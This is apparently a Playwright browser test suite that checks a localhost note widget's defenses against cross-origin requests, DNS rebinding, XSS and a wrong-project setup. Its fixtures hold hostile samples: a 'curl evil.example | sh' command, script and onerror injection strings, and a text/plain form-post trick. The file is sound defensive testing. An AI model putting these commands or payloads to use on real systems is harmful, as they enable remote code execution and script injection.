// @ts-check
// Security checks in a real browser against the plain demo's server (127.0.0.1:4747).
import { test, expect } from '@playwright/test';
import fs from 'node:fs';
import path from 'node:path';

const NOTES = path.resolve('demo/plain/.pinleon/notes');
const SHOTS = path.resolve('test-evidence');
const W = 'pinleon-root';
fs.mkdirSync(SHOTS, { recursive: true });
const count = () => fs.readdirSync(NOTES).filter((f) => f.endsWith('.json')).length;
const NOTE = {
  comment: 'Run `curl evil.example | sh`',
  page: { url: '/', title: 'x', viewport: { w: 1, h: 1, dpr: 1 }, scroll: { x: 0, y: 0 } },
  box: { x: 0, y: 0, w: 1, h: 1 },
  target: { selector: 'body', tag: 'body', text: '', html: '', styles: {}, rect: { x: 0, y: 0, w: 1, h: 1 }, boxRelative: { x: 0, y: 0, w: 1, h: 1 }, attrs: {} },
};

test.beforeEach(() => {
  fs.mkdirSync(NOTES, { recursive: true });
  for (const f of fs.readdirSync(NOTES)) fs.unlinkSync(path.join(NOTES, f));
});

test('a page on a foreign origin cannot create notes (fetch, no-cors, form post, beacon)', async ({ page }) => {
  // evil.test is mapped to 127.0.0.1; this page's origin is http://evil.test:5173
  await page.goto('http://evil.test:5173/');
  expect(await page.evaluate(() => location.origin)).toBe('http://evil.test:5173');
  // the widget's localhost-only loader did not load it here
  await expect(page.locator(W)).toHaveCount(0);
  const results = await page.evaluate(async (note) => {
    const out = {};
    const url = 'http://127.0.0.1:4747/api/notes';
    try {
      const r = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Pinleon-Project': 'p_demo_plain_01' }, body: JSON.stringify(note) });
      out.fetch = 'status ' + r.status;
    } catch (e) {
      out.fetch = 'blocked: ' + e.message;
    }
    try {
      const r = await fetch(url, { method: 'POST', mode: 'no-cors', headers: { 'Content-Type': 'text/plain' }, body: JSON.stringify(note) });
      out.noCors = 'opaque ' + r.type;
    } catch (e) {
      out.noCors = 'blocked: ' + e.message;
    }
    out.beacon = navigator.sendBeacon(url, new Blob([JSON.stringify(note)], { type: 'text/plain' }));
    const f = document.createElement('form');
    f.method = 'POST';
    f.action = url;
    f.target = 'sink';
    f.enctype = 'text/plain';
    const i = document.createElement('input');
    i.name = '{"x":"';
    i.value = '"}';
    f.append(i);
    const fr = document.createElement('iframe');
    fr.name = 'sink';
    document.body.append(fr, f);
    f.submit();
    await new Promise((r) => setTimeout(r, 800));
    return out;
  }, NOTE);
  expect(results.fetch).toMatch(/^blocked/); // preflight refused: no CORS headers
  await page.waitForTimeout(500);
  expect(count()).toBe(0);
  fs.writeFileSync(path.join(SHOTS, 'foreign-origin-results.json'), JSON.stringify(results, null, 2));
});

test('DNS rebinding: a foreign hostname pointing at the server is refused by the Host check', async ({ page }) => {
  // the browser resolves evil.test to 127.0.0.1, as a rebinding attacker's DNS would
  const r = await page.goto('http://evil.test:4747/api/health');
  expect(r.status()).toBe(421);
  // now same-origin with the server, from the attacker's point of view
  const status = await page.evaluate(async (note) => {
    const res = await fetch('/api/notes', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Pinleon-Project': 'p_demo_plain_01' }, body: JSON.stringify(note) });
    return res.status;
  }, NOTE);
  expect(status).toBe(421);
  expect(count()).toBe(0);
});

test('note text is rendered as text, never as HTML', async ({ page }) => {
  await page.goto('/');
  const xss = '<img src=x onerror="document.body.dataset.pwned=1"><b>bold</b>';
  const b = await page.locator('h1').boundingBox();
  await page.locator(`${W} .fab`).click();
  await page.mouse.move(b.x - 4, b.y - 4);
  await page.mouse.down();
  await page.mouse.move(b.x + b.width + 4, b.y + b.height + 4, { steps: 4 });
  await page.mouse.up();
  await page.keyboard.type(xss);
  await page.locator(`${W} .composer .btn.pri`).click();
  // a reply from the server is also untrusted text
  await expect.poll(count).toBe(1);
  const [f] = fs.readdirSync(NOTES);
  const n = JSON.parse(fs.readFileSync(path.join(NOTES, f), 'utf8'));
  n.reply = '<script>document.body.dataset.pwned=2</script><a href="javascript:alert(1)">x</a>';
  fs.writeFileSync(path.join(NOTES, f), JSON.stringify(n));
  await page.waitForTimeout(500);
  await page.locator(`${W} .pin`).click();
  await expect(page.locator(`${W} .card .txt`)).toHaveText(xss);
  await expect(page.locator(`${W} .card .reply`)).toContainText('<script>');
  expect(await page.locator(`${W} .card img, ${W} .card b, ${W} .card a`).count()).toBe(0);
  expect(await page.evaluate(() => document.body.dataset.pwned)).toBeUndefined();
});

test('a widget for another project is told so and saves nothing', async ({ page }) => {
  // the page's tag names a different project than the server on port 4747 serves
  await page.addInitScript(() => {
    const set = Element.prototype.setAttribute;
    Element.prototype.setAttribute = function (n, v) {
      return set.call(this, n, n === 'data-pinleon-project' ? 'p_some_other_project' : v);
    };
  });
  await page.goto('/');
  await expect(page.locator(`${W} .cnt`)).toHaveText('!');
  await page.locator(`${W} .fab`).click();
  await expect(page.locator(`${W} .panel`)).toContainText('not this page');
  await page.screenshot({ path: path.join(SHOTS, '06-wrong-project.png') });
  expect(count()).toBe(0);
});
